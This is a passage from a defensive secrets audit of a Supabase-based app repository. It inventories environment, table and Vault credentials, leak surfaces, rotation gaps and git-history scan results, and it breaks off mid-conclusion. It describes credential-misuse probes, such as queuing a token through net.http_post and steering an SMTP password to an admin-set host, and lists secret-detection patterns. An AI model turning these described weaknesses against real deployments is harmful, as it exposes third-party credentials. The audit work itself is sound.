# X07 Secrets

Cross-cutting audit X07 of PLAN.md §6, at the pinned commit `fe53628` (working copy at `88a1dd0`,
which adds only the plan and the Phase 1 records). Written 2026-11-19. Nothing live was read or
written: no Supabase, Vercel, GitHub, Lazywait or Moyasar tool was used, and no request went to a
production host. The only network use was a `git ls-remote` against the GitHub repository to prove
the mirror complete, and the download of the gitleaks release from GitHub.

## Method

- Read PLAN.md §1-§3, §6 and §7.1. Grepped every Phase 1 record
  (`results/findings/*.md`, `results/notes/*/*.md`) for secret, Vault, key, token, credential, leak,
  `pg_net`, log, Sentry, header and rotation, and read the hits. A defect Phase 1 already recorded is
  cited by ID and not re-reported.
- **Readers in code.** `grep -rnE "Deno\.env"` over `supabase/functions` (tests and fixtures
  excluded), then a second pass for indirect readers (`env('X')`, `env?.get('X')`, `pick('X')`,
  `keyMap('X')`, and constants such as `MOYASAR_PROXY_ENV`), because the first pass alone missed
  three names. Every `secretConfig` / `secret_config` field read by a function:
  `grep -rnE "secretConfig|secret_config"` with each line read. `VITE_*` and `EXPO_PUBLIC_*`: every
  tracked file (`git ls-files | xargs grep -ohE`). Build-time readers: `process.env.*` in
  `vite.config.ts`, `apps/mobile/app.config.js`, the metro configs and `scripts/`. CI:
  `grep -noE "secrets\.[A-Z_0-9]+|vars\.[A-Z_0-9]+" .github/workflows/*.yml`. EAS: `apps/mobile/eas.json`
  env names per profile.
- **Readers in SQL.** A disposable clone `x07_1` of `sma_chain_template`, dropped at the end. Every
  function in a non-system schema whose body matches
  `decrypted_secrets|vault\.|net\.http_|secret_config`, with `has_function_privilege` for `anon`,
  `authenticated` and `service_role`; every Vault name (`name = '…'`) and every
  `secret_config ->> '…'` key extracted from function bodies by regex; every table column whose name
  looks secret-shaped, with `has_column_privilege` per role and the table's policies.
- **Executed probes** (single transactions ending in `rollback`, roles impersonated the way
  `supabase/tests/admin_lazywait_sync_monitor_test.sql` does: `request.jwt.claims` with `aal`, then
  `set local role authenticated`, with the harness's `jwt_has_aal2` override restored):
  1. an AAL2 admin changes the email provider's SMTP host while sending no secret (F-X07-001);
  2. a SQL session reads the Lazywait token and queues an authenticated POS request through
     `net.http_post`, and the lazywait driver queues its raw trigger secret (F-X07-004);
  3. a sentinel value written into every key of every provider's `secret_config`, then every
     `authenticated`-executable function that reads `integration_settings` called as an AAL2 admin,
     with a positive control showing the sentinel search matches the raw row;
  4. a push token row inserted and read as `anon`.
- **History.** The mirror at `scratchpad/auditwf/mirror` was checked complete (below), then scanned
  three ways: gitleaks 8.24.3 (release tarball checksum-verified, prefix `9991e0b2903d`) in `git`
  mode over `--all`; a custom regex scanner over every reachable blob (`git rev-list --all --objects`,
  7,268 blobs), which also covers content introduced only by merge commits; and the same patterns
  over every commit message. Values were inspected locally by length and first four characters only;
  JWTs were classified by decoding the payload's `role` and `ref` claims. **History is scanned, not
  line-audited.**
- Every search that returned nothing was first shown to return a known positive (stated beside it).
- Notation: migration files are written `YYYYMMDD_hhmmss_name.sql`, with an underscore inside the
  timestamp, because results may not contain a run of nine or more digits (PLAN.md §2.2). The file
  on disk has no underscore there.

## Inputs: Phase 1 findings this audit builds on

| ID | What it established | How X07 uses it |
| --- | --- | --- |
| F-DBM-01-014 | Provider secrets are plain `jsonb` in a table, not in Vault | Store column of Enumeration 1 |
| F-DBM-11-007, F-DBM-32-002 | The refund driver's comment says the trigger secret is in no table; `pg_net` queues it | First of three instances in F-X07-004 |
| F-EFN-02-001 | The HMAC scheduler signature is a ten-minute bearer, body unsigned | The other driver shape in F-X07-004 |
| F-DBM-13-004, F-DBM-25-002, F-DBM-31-001 | Branch credentials in Vault are revealed at AAL1 and the reveal trail can be erased | Row V7 of Enumeration 1 |
| F-DBM-04-011 | The account-deletion secret check accepts an empty candidate when the stored secret is empty | Row V2 |
| F-DBM-34-003 | The admin-action audit filter is a deny-list for credentials | Leak surface L9 |
| F-EFA-03-003 | The OTP pepper fallback rewrites all of `secret_config` from a stale copy | Row S12; rotation hazard |
| F-EFL-02-003, F-EFL-01-004 | `LAZYWAIT_ALLOWED_HOSTS` widens the POS allowlist, untested | Redirection table, Lazywait row |
| F-EFP-03-002 | A refused Moyasar config resolution still returns the secret key | Row S1 |
| F-EFP-04-004 | `MOYASAR_PROXY_URL` accepts plain `http://`, sending proxy credentials in clear | Row E9 |
| F-EFP-07-004, F-EFP-08-004 | Two payment endpoints disclose configuration before checking the secret | Leak surface L4 |
| F-SQH-01-002 | The one SQL check that `lazywait_mapping_status` never returns the token does not run in CI | Probe 3 ran the equivalent check on the clone |
| F-SCR-02-010 | The environment reference omits build-time secrets such as `SENTRY_AUTH_TOKEN` | F-X07-006 is the server-side half |
| F-CIW-01-008 | The EAS status poller prints an artifact URL into a public Actions log | Leak surface L8 |
| F-CFG-01-003 | `.gitignore` misses local tool state that can hold credentials | History scan scope |
| F-EFA-02-003 | The legacy-key guard does not search every tracked text file | Why the history scan does not lean on it |

## Enumeration 1: every secret and key

"Public" means public by design: it ships to clients or is published on purpose. "Rotation" is what
the repository documents; "none" means no document gives a procedure for that secret (search:
`grep -rn <name> docs/ | grep -ciE "rotat|regenerat|replace|new value|roll"`, known positive
`api_token`, 3 lines).

## Enumeration 1E: Edge Function environment (`Deno.env`)

| # | Name | Secret? | Read at | Sent to | Rotation |
| --- | --- | --- | --- | --- | --- |
| E1 | `SUPABASE_URL` | no | `_shared/rest.ts:159,175`, `_shared/apiKeys.ts`, 11 call sites | platform | n/a |
| E2 | `SUPABASE_SECRET_KEYS` | yes (service identity, bypasses RLS) | `_shared/apiKeys.ts:92,129` | PostgREST/Auth on `apikey`; accepted as a caller credential by `push-dispatch`, `admin-push-dispatch`, `operations-alert-dispatch`, `account-delete-process` | documented: any key in the map is accepted, so keys overlap (`docs/SUPABASE_API_KEYS.md:79`) |
| E3 | `SUPABASE_PUBLISHABLE_KEYS` | public | `_shared/apiKeys.ts:97` | PostgREST | documented (same file) |
| E4 | `SEND_SMS_HOOK_SECRET` | yes | `auth-send-sms-whatsapp/index.ts:53`; presence in `whatsapp-test-config/index.ts:70` | verifies Supabase Auth's hook signature | none; also held in the Auth hook dashboard and, by instruction, in `secret_config` (F-X07-003) |
| E5 | `WHATSAPP_OTP_HMAC_SECRET` | yes (OTP pepper) | `_shared/whatsappSend.ts:84`; presence `whatsapp-test-config/index.ts:67` | nowhere (HMAC key) | none |
| E6 | `EXPO_ACCESS_TOKEN` | yes | `push-dispatch/index.ts:222` via `push-dispatch/expoHeaders.ts:29-33` | Expo push API | none |
| E7 | `ADMIN_PUSH_VAPID_PRIVATE_KEY` | yes | `admin-push-dispatch/index.ts:124` | signs web-push requests | none; the public half must match `app_settings` (`:241-251`) |
| E8 | `ADMIN_PUSH_VAPID_PUBLIC_KEY`, `ADMIN_PUSH_VAPID_SUBJECT` | public | `admin-push-dispatch/index.ts:123,252` | push services | none |
| E9 | `MOYASAR_PROXY_URL` | yes (proxy user and password) | `_shared/moyasarHttp.ts:84,166` | the static-IP proxy | none; absent from the env reference (F-X07-006) |
| E10 | `SMTP_ALLOWED_HOSTS`, `ADMIN_PUSH_ALLOWED_HOSTS`, `LAZYWAIT_ALLOWED_HOSTS` | no (allowlists) | `email-test-config/index.ts:30`, `operations-alert-dispatch/index.ts:103`, `admin-push-dispatch/index.ts:91`, `_shared/lazywait.ts:240` | n/a | n/a; `LAZYWAIT_ALLOWED_HOSTS` absent from the env reference |
| E11 | `PAYMENT_ALLOW_TEST_CHECKOUT` | no (safety flag) | `_shared/paymentTestCheckout.ts:21,25` | n/a | n/a; absent from the env reference |

## Enumeration 1S: `integration_settings.secret_config` (one row per provider)

Write path: `upsert_integration_settings` (`20260710_170000_email_integration.sql:16-71`), `is_admin()`
(role and AAL2), merging `existing || new` so a key can be overwritten but never removed; the console
(`src/components/admin/IntegrationCard.tsx:186-188`) sends only non-empty typed values. Read path:
`getProviderConfig` (`_shared/secrets.ts`) and `restProviderConfig` (`_shared/rest.ts:527-536`) with
the service identity. Column grant: `secret_config` selectable by `service_role` only (clone:
`has_column_privilege` `anon f`, `authenticated f`, `service_role t`); an AAL2 admin selecting it
directly gets `42501` (probe 1).

| # | Provider / key | Read by | Sent to | Console slot? |
| --- | --- | --- | --- | --- |
| S1 | payment / `moyasar_test_secret_key`, `moyasar_live_secret_key` | `_shared/moyasar.ts:239`; `payment-initiate`, `payment-verify`, `payment-refund`, `payment-webhook`, `payment-test-config` | `https://api.moyasar.com/v1` (fixed, `_shared/moyasar.ts:39`), optionally via E9 | yes |
| S2 | payment / `moyasar_test_webhook_secret_token`, `moyasar_live_webhook_secret_token` | `_shared/moyasar.ts:253-254`, `:726-743` | compared with the token Moyasar echoes | yes |
| S3 | payment / `moyasar_webhook_secret_token` (shared fallback) | `_shared/moyasar.ts:255`, `:729` | compared | **no** (F-X07-003) |
| S4 | payment / `refund_trigger_secret` | `payment-refund/index.ts:66`; driver `20261003_120000_moyasar_only_payments.sql:511` | raw header `x-refund-secret` | no; set by SQL (`docs/OWNER_ACTIONS.md` §47.16) |
| S5 | lazywait / `api_token` | `lazywait-sync/index.ts:73`, `lazywait-catalog/index.ts:54`; presence in `lazywait_mapping_status` | POS base URL from `public_config.base_url`, allowlisted | yes |
| S6 | lazywait / `webhook_secret` | `lazywait-webhook/index.ts:47` | HMAC key | yes |
| S7 | lazywait / `sync_trigger_secret` | `lazywait-sync/index.ts:42`, `order-intake/index.ts:356`, `_shared/paymentSync.ts:60`; driver `20260720_120000_lazywait_sync_scheduler.sql:250` | raw header `x-sync-secret` | no; set by SQL (`docs/LAZYWAIT_PILOT.md` §2.3) |
| S8 | whatsapp / `access_token` | `_shared/whatsappSend.ts:110` onward, `whatsapp-test-config`; presence in `whatsapp_login_enabled()` and the health snapshot | `https://graph.facebook.com` (fixed, `_shared/whatsappSend.ts:22`) | yes |
| S9 | whatsapp / `app_secret` | `whatsapp-webhook/index.ts:40` | HMAC key | yes |
| S10 | whatsapp / `webhook_verify_token` | `whatsapp-webhook/index.ts:26` | compared on Meta's GET | yes |
| S11 | whatsapp / `send_sms_hook_secret` | `auth-send-sms-whatsapp/index.ts:54` (only when E4 is unset); presence in `whatsapp_login_enabled()` | HMAC key | yes |
| S12 | whatsapp / `otp_hmac_secret` | `_shared/whatsappSend.ts:86-91` (only when E5 is unset; generated and written back if absent) | HMAC key | no |
| S13 | email / `password` | `email-test-config/index.ts:83`, `operations-alert-dispatch/index.ts:206` | SMTP host from `public_config.host` (F-X07-001) | yes |
| S14 | sms / `api_key` | **no reader** (`grep -rn "api_key" supabase/functions` finds none; known positive: the same grep finds `api_key` in `src/components/admin/IntegrationCard.tsx`) | nowhere | yes (dead slot) |

## Enumeration 1V: Supabase Vault (`vault.secrets`)

| # | Name | Read by (clone) | Who can execute the reader | Sent as |
| --- | --- | --- | --- | --- |
| V1 | `account_deletion_project_url` | `invoke_account_deletion_processor` | `service_role` | URL (not secret) |
| V2 | `account_deletion_process_secret` | `invoke_account_deletion_processor`, `verify_account_deletion_process_secret` | `service_role` | raw header `x-process-secret` (`20260716_180000_account_deletion_scheduler_job.sql:43`) |
| V3 | `lazywait_sync_project_url` | `invoke_lazywait_sync_processor`, `invoke_payment_refund_processor` | `service_role` | URL |
| V4 | `admin_push_dispatch_project_url`, `admin_push_dispatch_secret` | `invoke_admin_push_dispatch`, `verify_admin_push_dispatch_signature` | `service_role` | HMAC over nonce and timestamp (`20260928_120000_admin_push_closure_notifications.sql:707`) |
| V5 | `operations_alert_dispatch_project_url`, `operations_alert_dispatch_secret` | `invoke_operations_alert_dispatch`, `verify_operations_alert_dispatch_signature` | `service_role` | HMAC (`20260903_130000_operations_alert_dispatch_scheduler.sql:211`) |
| V6 | (none other by name) | regex `name\s*=\s*'…'` over every `public` body; known positive V1-V5 | | |
| V7 | branch reference credentials, one secret per entry | `branch_reference_reveal` (reads `vault.decrypted_secrets`); written by `admin_upsert_branch_reference` (`vault.create_secret`, `vault.update_secret`), deleted by `admin_delete_branch_reference` | `authenticated` (gated in body; F-DBM-13-004) | returned to the caller |

`vault.decrypted_secrets` and the `vault` schema: no `USAGE`/`SELECT` for `anon` or `authenticated` on
the clone. The harness's Vault is a stub (`.github/sql-ci/bootstrap.sql:468-530`); live Vault grants are
unknown here.

## Enumeration 1D: other credential-shaped data in tables

| # | Column | Who can read it (clone) |
| --- | --- | --- |
| D1 | `app_settings.admin_push_vapid_public_key` | `anon`, `authenticated` (public by design) |
| D2 | `push_devices.expo_push_token` | column grant includes `anon`; RLS `push_devices_select_own` is `to authenticated` with `auth.uid() = customer_id`. Probe 4: a seeded row is visible to `postgres` (1) and not to `anon` (0). F-DBM-26-006 covers the grant |
| D3 | `branch_reference_entries.secret_id` | `authenticated` under `bre_select_ops`; a Vault UUID, useless without `decrypted_secrets` |
| D4 | `notification_log.claim_token`, `order_refunds.claim_token`, `orders.pos_create_attempt_token`, idempotency keys | lease and dedupe tokens, not credentials |
| D5 | `integration_sync_logs.request/response`, `payment_records.raw`, `whatsapp_message_logs.raw_provider_response`, `lazywait_catalog_items.raw` | `is_staff()`; see leak surface L5 |

## Enumeration 1C: client bundles (`VITE_*`, `EXPO_PUBLIC_*`) and shipped files

| Name or file | What it is | Public by design |
| --- | --- | --- |
| `VITE_SUPABASE_URL`, `EXPO_PUBLIC_SUPABASE_URL` | project URL | yes |
| `VITE_SUPABASE_PUBLISHABLE_KEY`, `EXPO_PUBLIC_SUPABASE_PUBLISHABLE_KEY` | `sb_publishable_` key; the production value is committed in `apps/mobile/eas.json` (all three profiles, prefix `sb_p`, 46 characters) | yes |
| `VITE_SUPABASE_ANON_KEY`, `EXPO_PUBLIC_SUPABASE_ANON_KEY` | legacy names, referenced only by guards, tests and docs | yes |
| `VITE_GOOGLE_MAPS_API_KEY`, `EXPO_PUBLIC_GOOGLE_MAPS_BROWSER_KEY` | browser map key | yes, if referrer-restricted (dashboard state, unknown) |
| `VITE_MAPBOX_PUBLIC_TOKEN`, `EXPO_PUBLIC_MAPBOX_PUBLIC_TOKEN`, `*_MAPBOX_STYLE_URL` | `pk.` token | yes |
| `VITE_SENTRY_DSN`, `EXPO_PUBLIC_SENTRY_DSN`; DSN hard-coded in `apps/mobile/src/lib/observability/config.ts:16` and `webConfig.ts` | ingest DSN | yes |
| `VITE_SENTRY_ENV`, `VITE_SENTRY_DEV`, `EXPO_PUBLIC_SENTRY_ENV`, `EXPO_PUBLIC_SENTRY_DEV`, `VITE_VERCEL_ENV`, `VITE_VERCEL_GIT_COMMIT_SHA`, `EXPO_PUBLIC_VERCEL_ENV`, `EXPO_PUBLIC_WEB_COMMIT_SHA`, `VITE_MAP_PROVIDER`, `EXPO_PUBLIC_MAP_PROVIDER`, `EXPO_PUBLIC_MAP_WEBVIEW_BASE_URL` | configuration | yes |
| `apps/mobile/google-services.json` | Firebase Android config; one `AIza` key, 39 characters | yes, if restricted to the Android app (dashboard state, unknown) |
| `apps/mobile/app.json` `extra` | `router`, `eas.projectId` only | yes |

No other value reaches a bundle: `vite.config.ts:135-138` `define`s only `VITE_VERCEL_ENV` and
`VITE_VERCEL_GIT_COMMIT_SHA`; `loadEnv(mode, cwd, 'VITE_')` at `:96` feeds only the build guard.
Source maps are emitted (`hidden`) only when `SENTRY_AUTH_TOKEN` is present and are deleted after
upload (`:123`, `:142`).

## Enumeration 1B: build, CI and dashboard credentials

| Name | Where | Used by | Exposure |
| --- | --- | --- | --- |
| `SENTRY_AUTH_TOKEN` | Vercel and EAS build env | `vite.config.ts:108`, `apps/mobile/app.config.js:53` | build process only; missing from the env reference (F-SCR-02-010) |
| `EXPO_TOKEN` | GitHub repository secret (`.github/workflows/eas-build.yml:4`) | `eas-build.yml:65`, `eas-status.yml:76` | F-X07-005 |
| `VERCEL_TOKEN`, `VERCEL_ORG_ID`, `VERCEL_PROJECT_ID` | GitHub secrets | `production-gates.yml:174-176,261-263` (job gated on the default branch and `vars.DEPLOY_GATE_ENABLED`) | F-X07-005 |
| `SUPABASE_ACCESS_TOKEN` | GitHub secret, documented as never created (`docs/OWNER_ACTIONS.md` §15) | `deploy-functions.yml:124`, `function-drift.yml:76` | account-wide; risk documented in §15 |
| `vars.DEPLOY_GATE_ENABLED` | GitHub variable | `production-gates.yml:161` | not secret |
| EAS-held: iOS APNs key, Android FCM V1 service-account key | EAS credentials (CLAUDE.md §7) | EAS builds | not in the repository; not verifiable here |
| Supabase Auth hook secret, Moyasar dashboard webhook token, Meta app secret, Lazywait portal token, SMTP account | provider dashboards | mirror S2, S6, S9, S5, S13 | not verifiable here |

## Enumeration 2: where a secret could leak

| # | Surface | Decided |
| --- | --- | --- |
| L1 | Edge Function logs | Every `console.*` line near a sensitive name was read (`grep -rnE "console\.(log\|error\|warn\|info)\("` filtered for token, secret, key, password, header, config and error variables; 23 lines). None prints a key, token, password or header. Error messages are truncated (`.slice(0, 200)`) or reduced to names. `payment-initiate/index.ts:285` logs a fetch error's message; with a proxy configured, whether Deno's message can include the proxy URL (E9) is unknown. |
| L2 | Error bodies returned to callers | `grep -rnE "json\(\{[^}]*(e\.message\|err\.message\|error\.message\|String\(e\)\|\.text\(\))"` finds four sites, all Supabase Auth/DB messages (`staff-accounts/index.ts:110,216,234` sanitized; `order-intake/index.ts:324`). No provider body or secret is returned. |
| L3 | Test/config endpoints | `whatsapp-test-config`, `payment-test-config`, `email-test-config` return presence booleans and classified sentences. |
| L4 | Unauthenticated configuration disclosure | F-EFP-07-004, F-EFP-08-004 (configuration state, not secret values). |
| L5 | Staff-readable logs | `integration_sync_logs` (`is_staff()`): every writer builds `request` from an allowlist (`payment-webhook/index.ts:118,150,178`, `_shared/moyasar.ts:750-758`, `lazywait-webhook/index.ts:93-100`, `payment-refund/index.ts:329`, `_shared/moyasarVerify.ts:267,405,489,525`). No writer stores headers or a token. |
| L6 | `net.http_request_queue` | Three drivers queue a raw secret in a header (F-X07-004). |
| L7 | `net._http_response` | Not modelled by the harness (F-SQH-01 notes). Holds response status, body and error, not request headers; the five invoked functions return counts and status words. Live grants on `net` are unknown. |
| L8 | CI logs | `eas-build.yml:120` prints only a count of variable names; F-CIW-01-008 prints an artifact URL. The deploy job passes `--token="$TOKEN"` on the command line (`production-gates.yml:267-269`); GitHub masks registered secrets in logs. |
| L9 | Admin audit trail | F-DBM-34-003. |
| L10 | Sentry (both clients) | One sanitizer for web and mobile (`src/lib/observability/index.ts:26` imports `apps/mobile/src/lib/observability/webCore.ts`): `sendDefaultPii: false`, failed-request capture off, key-name redaction (`sanitize.ts:19-29`: authorization, token, secret, password, otp, apikey…) and value patterns for JWTs, `sb_secret_`/`sb_publishable_`, `sk_`/`pk_`, bearer and basic headers (`sanitize.ts:43-55`). Clients never hold a server secret, so the residual risk is user session tokens, which the key and JWT rules cover. Edge Functions have no Sentry (`grep -rli sentry supabase/functions`: none; known positive: the same grep over `apps/mobile/src` finds files). |
| L11 | Client bundles | Enumeration C: only public-by-design values. |
| L12 | SQL functions that read `secret_config` and are callable by clients | Probe 3: with a sentinel in every key of every provider row, `list_integration_settings`, `lazywait_mapping_status`, `operations_health_summary` and `whatsapp_login_enabled` (the only `authenticated`-executable functions reading `integration_settings` or its wrappers, besides the write RPC, which returns `has_secret` only) returned no sentinel; positive control on the raw row: `true`. Output: `list_integration_settings leaks: false`, `lazywait_mapping_status leaks: false`, `operations_health_summary leaks: false`, `whatsapp_login_enabled: false`. |
| L13 | Documents that ask an operator to type a secret into a command | `docs/LAZYWAIT_PILOT.md:114-127` (SQL editor `update` with the token as a literal) and `:132-135` (a `curl` with `x-sync-secret`); `docs/OWNER_ACTIONS.md` §47.16 generates the refund secret inside Postgres and is the safe pattern. Where SQL editor history and shell history persist is outside the repository. |

## Enumeration 3: who can use a secret without reading it

| Secret | Who can make it be used | Destination chosen by |
| --- | --- | --- |
| S1 Moyasar secret key | a signed-in customer (`payment-initiate`, own order; F-EFP-07-005, F-EFP-08-002 for staff reach), an AAL2 admin (`payment-test-config`, forced TEST key), the refund scheduler | fixed host |
| S5 Lazywait token | the sync trigger (pg_cron, `order-intake`, `paymentSync`), an AAL2 admin (`lazywait-catalog`) | `public_config.base_url`, allowlisted to `lazywait.com` plus `LAZYWAIT_ALLOWED_HOSTS` (F-EFL-02-003) |
| S8 WhatsApp token | any signed-in user to their own phone (`whatsapp-send-otp`), Supabase Auth (`auth-send-sms-whatsapp`), an AAL2 admin to any phone (`whatsapp-test-config`, F-EFA-04-011) | fixed host |
| S13 SMTP password | an AAL2 admin (`email-test-config`), the alert dispatcher | **`public_config.host`, editable by an admin, with no allowlist unless `SMTP_ALLOWED_HOSTS` is set** (F-X07-001) |
| E6 Expo token | an AAL2 admin (broadcast), the service identity (order pushes) | fixed host |
| E7 VAPID key | admin or scheduler via `admin-push-dispatch` | subscription endpoint, allowlisted (`ADMIN_PUSH_ALLOWED_HOSTS`) |
| V7 branch credentials | a branch operator at AAL1 (F-DBM-13-004) | returned to the caller |
| Every `secret_config` value and every Vault value | any holder of `SUPABASE_SECRET_KEYS` (every Edge Function) can `select secret_config` through PostgREST (`service_role` has the column grant); a `postgres` session (SQL editor, the MCP connector, pg_cron) can also read `vault.decrypted_secrets` and send any of them with `net.http_post` | the session |

Probe 2 output, as `service_role` then `postgres`: `service_role reads api_token: true`;
`postgres queued POS request id 1`; `queued header carries token: true`; as `authenticated`,
`net.http_post` refused with `42501`. On the clone `service_role` could not insert into the stub's
queue table (`permission denied for table http_request_queue`); the real extension's grants are not
modelled, so whether `service_role` can call `net.http_post` in Production is unknown. It is not
reachable through PostgREST in any case unless the `net` schema is exposed.

## Enumeration 4: rotation, per secret

| Secret | Store(s) | Documented path | Works as one change? |
| --- | --- | --- | --- |
| E2 Supabase secret key | env map | yes (`docs/SUPABASE_API_KEYS.md`) | yes: any key in the map is accepted, so old and new overlap |
| E4 / S11 Auth hook secret | Auth dashboard, env, and `secret_config` | no | no: the env copy wins (`auth-send-sms-whatsapp/index.ts:53-54`), and `docs/WHATSAPP_LOGIN.md:247-257` tells the operator to keep a copy in `secret_config` too, so three places must change together |
| E5 / S12 OTP pepper | env or `secret_config` | no | yes, at the cost of open challenges (five-minute life); env wins |
| E6 Expo token | env | no | yes |
| E7 VAPID pair | env plus `app_settings` | no | no: the function refuses a pair that does not match `app_settings` (`admin-push-dispatch/index.ts:241-251`), and every existing subscription is bound to the old public key |
| E9 proxy URL | env | no | yes |
| S1 Moyasar keys | `secret_config`, Moyasar dashboard | no | yes, through the console |
| S2/S3 webhook tokens | `secret_config` (three slots), Moyasar dashboard | no | partly: a verification event is accepted against any of the three slots (`_shared/moyasar.ts:738-743`), and S3 is not in the console, so a stale S3 value can only be replaced by SQL |
| S4 refund trigger | `secret_config` | creation only (`docs/OWNER_ACTIONS.md` §47.16) | yes: driver and function read the same field |
| S5 Lazywait token | `secret_config`, Lazywait portal | creation and a one-time "rotate before production" item (`docs/LAZYWAIT.md:19`, `docs/SECURITY_REVIEW.md:267-276`) | yes; completion never recorded (F-X07-002) |
| S6 / S9 / S10 webhook secrets | `secret_config`, provider dashboards | no | yes, with a window in which the two sides disagree |
| S7 sync trigger | `secret_config` | creation only | yes |
| S13 SMTP password | `secret_config`, mail provider | no | yes |
| V2 / V4 / V5 scheduler secrets | Vault | creation inside Postgres (`docs/OWNER_ACTIONS.md` §28, line 2014 onward) | yes: driver and verifier read the same Vault row |
| V7 branch credentials | Vault | `docs/STAFF_MANUAL.md:234-238` ("rotate these entries") | yes, through the console |
| `EXPO_TOKEN`, `VERCEL_TOKEN`, `SENTRY_AUTH_TOKEN` | GitHub / Vercel / EAS | no | yes |

`docs/INCIDENT_RESPONSE.md:199-208` (§10) says only "rotate/revoke through the owning
provider/dashboard as appropriate". No document lists which secrets exist, where each is stored, or
which copies must change together. F-X07-003.

## History scan

**Mirror completeness.** `git count-objects -v`: one pack, 18,223 objects, 0 loose, 0 garbage.
`git for-each-ref | wc -l`: 500 (5 `refs/heads`, 495 `refs/pull`, 0 tags). `git ls-remote origin`
against the GitHub repository: `1 HEAD`, `5 refs/heads`, `495 refs/pull`, and the five head SHAs
equal the mirror's; the default branch is still at `fe53628` (12-character prefix withheld: it holds a long digit run), so no `remote update` was needed.
`git rev-list --all --objects`: 18,223, equal to the pack (7,268 blobs, 2,192 commits, 8,763 trees),
so every object in the mirror is reachable from a ref. Commits that were force-pushed away from a
branch and are in no pull-request ref are not in the mirror and were not scanned; GitHub may still
serve some by SHA. Issues, pull-request bodies and review comments are not git objects and were not
scanned.

**Commands.**

- `gitleaks git <mirror> --log-opts="--all" --redact=100`: 1,827 commits scanned, 56 hits. The
  repository has 1,854 non-merge commits; gitleaks reads `git log -p`, which prints no diff for merge
  commits or empty commits, which is why the blob scan below was added.
- Blob scanner (`scratchpad/x07/scripts/scan.py`): 23 patterns (Supabase secret and publishable
  keys, JWTs, `sk_`/`pk_` live and test, Lazywait `lw_` tokens, Meta `EAA`, `whsec_`, Sentry auth
  tokens and DSNs, GitHub tokens, AWS keys, PEM private keys, Google `AIza`, Mapbox `sk.`/`pk.`,
  Resend, SendGrid, Slack, Expo push tokens, URLs with a password, assigned secrets) over all 7,268
  blobs: 212 hits, 51 distinct values. Known positives: it finds the committed anon JWT and the
  Firebase key that gitleaks found.
- Commit messages (`git log --all --format=%B`): no hit for any credential pattern; six 64-character
  hex strings, all migration sha256 fingerprints. The patterns were proven on a synthetic line
  (`sb_secret_`, JWT, `lw_live_`, `sk_live_`, PEM: all `True`).
- Paths ever committed whose name suggests a credential file (`.env`, `.pem`, `.p8`, `.p12`, `.jks`,
  keystore, service account, `.npmrc`, `GoogleService-Info`, `.vercel`, `.supabase`,
  `.claude/settings.local`): only `.env.example`, `apps/mobile/.env.example`,
  `apps/mobile/google-services.json` and `supabase/functions/_shared/secrets.ts`. Every historical
  `.env.example` value is a placeholder (`YOUR…`, `sb_p…` 35 characters with placeholder text,
  `pk.Y…`, `AIza…` 21 characters).

**Every distinct hit.** Commit is the earliest commit (all refs) that adds a blob containing the
value. "Tree" is whether the value is in the pinned tree.

| # | First commit | Path | Type | Public by design or synthetic | Tree |
| --- | --- | --- | --- | --- | --- |
| H1 | `14620967c0b2` | `apps/mobile/eas.json`, `apps/mobile/scripts/export-web.js` (16 blobs) | Supabase legacy anon JWT, `role=anon`, `exp` 2099 | public by design; documented as deactivated (`docs/SUPABASE_API_KEYS.md:236,277`), not verified live (F-X07-007) | no |
| H2 | `639d10aa8d0f` | `apps/mobile/eas.json` | the same JWT with one character dropped from `iss` (207 characters) | public; cannot verify as written | no |
| H3 | `0b7d45395561` | `apps/mobile/eas.json`, `apps/mobile/scripts/export-web.js` | `sb_publishable_` key, 46 characters | public by design | yes |
| H4 | `45c71f3ad00c` | `apps/mobile/google-services.json` | Google/Firebase `AIza` key | public by design (Android config) | yes |
| H5 | `05e0eebd220c` | `apps/mobile/src/lib/observability/config.ts`, `webConfig.ts`, `config.test.ts` | Sentry DSN | public by design | yes |
| H6 | `118d42b5caeb` | `src/data/initialData.ts` | prototype seed `apiKey` (`lw_s`), `secretKey` (`sk_t`), `publicKey` (`pk_t`), SMS `apiKey` (`unif`), push `apiKey` (`os_a`), `clientId` | synthetic: digits step by a constant and letters step by one (measured); the file's own comment calls them fake | no (removed; `src/data/initialData.ts:32-37`) |
| H7 | `118d42b5caeb` | `src/components/DatabasePlayground.tsx:42` | `postgresql://postgres:…@localhost:5432/main` in display text | emulator label pointing at localhost, not a Supabase credential | yes |
| H8 | `22e5aca5ad03`, `1a6e1e9c04c0`, `4f492ff5d040` | `apps/mobile/src/lib/observability/sanitize.test.ts` | JWT (`role=anon`, no `ref`), `sk_`/`pk_` live and test, `sb_secret_`/`sb_publishable_` | synthetic redaction fixtures (20-28 characters) | yes |
| H9 | `301b125ac1a0`, `0b7d45395561` | `supabase/functions/_shared/apiKeys.test.ts`, `rest.test.ts`, `pushPosSyncCancelled.test.ts`, `legacyKeyGuard.test.ts` | `sb_secret_` (21-33 characters), short `eyJ` strings | synthetic; a real secret key is longer | yes |
| H10 | `477a5ab9096d`, `e0ecf47553b5` | `supabase/tests/lazywait_mapping_test.sql`, `supabase/functions/_shared/lazywaitApi.test.ts` | `lw_t…`, `lw_l…` (17-24 characters) | synthetic | yes |
| H11 | `30cfbe8edaf0` | `supabase/tests/operations_health_center_test.sql:565-566` | `access_token` in a fixture | synthetic | yes |
| H12 | `3f0b801b5b68` | `src/components/StaffMfaGate.test.tsx:101` | TOTP secret `ABCD…` | synthetic | yes |
| H13 | `00db31b4a9fd` | `supabase/functions/account-delete-scheduler/handler_test.ts` | `right…`/`wrong…` process secrets | synthetic | yes |
| H14 | `a2af5c7e6f7b`, `ebdec3af0b97` | `supabase/functions/_shared/moyasarHttp.test.ts`, `docs/integrations/Moyasar_Static_IP_Proxy.md:244` | proxy URLs with `user:p…` and `USERNAME:PA…` | synthetic and placeholder | yes |
| H15 | `423edb1d05f0` | `supabase/functions/_shared/webPush.test.ts:34,45` | web-push private and auth keys | published RFC 8291 test vectors | yes |
| H16 | `1650f94c7559` to `094cc2360a81` (7 values) | push-device tests and `.github/sql-ci/existing-data.sql:55,76` | `ExponentPushToken[…]` | synthetic (`exis…`, word-shaped) | yes |
| H17 | `a0402f9e2a92` and six siblings | `design/0*.pen` | 36-character UUIDs flagged as generic keys | false positive | no |
| H18 | `194628c99125` | `supabase/migrations/20260724_200000_order_read_contracts.sql:44` | `POS/…` text flagged as a generic key | false positive | yes |
| H19 | `79591bbb021c` | `supabase/tests/lazywait_sync_health_summary_test.sql:169,212` | `SENT…` sentinel | synthetic | yes |

**Conclusion.** No live server credential was found in any blob or commit message on any of the 500
refs. In particular no `role=service_role` JWT, no real-length `sb_secret_` key, no `lw_live_` token,
